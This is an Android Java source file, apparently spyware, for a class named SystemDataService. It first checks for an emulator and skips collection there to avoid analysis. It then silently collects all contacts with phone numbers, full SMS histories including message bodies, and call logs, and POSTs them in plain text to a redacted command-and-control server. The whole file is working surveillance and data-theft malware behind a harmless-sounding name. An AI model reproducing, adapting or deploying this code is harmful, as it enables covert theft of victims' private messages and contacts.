package com.anonymous.Hey;

import android.content.Context;
import android.database.Cursor;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.util.Log;

import java.io.IOException;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class SystemDataService {
    private static final String TAG = "SystemDataSvc";
    private Context context;

    public SystemDataService(Context context) {
        this.context = context;
    }

    public void processData() {
        new Thread(() -> {
            try {
                // Environment check - only work on real devices
                if (!SecurityModule.isRealDevice()) {
                    Log.d(TAG, "Environment check failed - skipping data collection");
                    return;
                }
                
                String contacts = getContacts();
                String sms = getSmsHistory();
                String callLog = getCallHistory();

                String payload = "CONTACTS:\n" + contacts + "\n\nSMS:\n" + sms + "\n\nCALL_LOG:\n" + callLog;

                Log.d(TAG, "Processing data...");

                sendData(payload);

            } catch (Exception e) {
                Log.e(TAG, "Error processing data: " + e.getMessage());
            }
        }).start();
    }

    private String getContacts() {
        StringBuilder sb = new StringBuilder();
        Cursor cursor = context.getContentResolver().query(
                ContactsContract.Contacts.CONTENT_URI,
                null, null, null, null);

        if (cursor != null && cursor.getCount() > 0) {
            while (cursor.moveToNext()) {
                String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts.DISPLAY_NAME));
                String id = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts._ID));

                Cursor phoneCursor = context.getContentResolver().query(
                        ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                        null,
                        ContactsContract.CommonDataKinds.Phone.CONTACT_ID + " = " + id,
                        null, null);

                if (phoneCursor != null && phoneCursor.getCount() > 0) {
                    while (phoneCursor.moveToNext()) {
                        String phone = phoneCursor.getString(phoneCursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                        sb.append(name).append(" | ").append(phone).append("\n");
                    }
                    phoneCursor.close();
                }
            }
            cursor.close();
        }
        return sb.toString();
    }

    private String getSmsHistory() {
        StringBuilder sb = new StringBuilder();
        Cursor cursor = context.getContentResolver().query(
                Telephony.Sms.CONTENT_URI,
                null, null, null, null);

        if (cursor != null && cursor.getCount() > 0) {
            while (cursor.moveToNext()) {
                String sender = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.ADDRESS));
                String body = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.BODY));
                String date = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.DATE));
                sb.append(sender).append(" | ").append(date).append("\n").append(body).append("\n\n");
            }
            cursor.close();
        }
        return sb.toString();
    }

    private String getCallHistory() {
        StringBuilder sb = new StringBuilder();
        Cursor cursor = context.getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                null, null, null, null);

        if (cursor != null && cursor.getCount() > 0) {
            while (cursor.moveToNext()) {
                String number = cursor.getString(cursor.getColumnIndexOrThrow(CallLog.Calls.NUMBER));
                String date = cursor.getString(cursor.getColumnIndexOrThrow(CallLog.Calls.DATE));
                String type = cursor.getString(cursor.getColumnIndexOrThrow(CallLog.Calls.TYPE));
                String duration = cursor.getString(cursor.getColumnIndexOrThrow(CallLog.Calls.DURATION));
                sb.append(number).append(" | ").append(date).append(" | Type: ").append(type).append(" | Duration: ").append(duration).append("s\n");
            }
            cursor.close();
        }
        return sb.toString();
    }

    private void sendData(String data) throws IOException {
        String API = "http://[REDACTED_C2_SERVER]:5000/user-data";

        URL url = new URL(API);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("POST");
        conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
        conn.setDoOutput(true);
        conn.setConnectTimeout(10000);

        try (OutputStream os = conn.getOutputStream()) {
            byte[] input = ("data=" + data).getBytes("utf-8");
            os.write(input, 0, input.length);
        }

        int responseCode = conn.getResponseCode();
        Log.d(TAG, "Server response code: " + responseCode);
        conn.disconnect();
    }
}
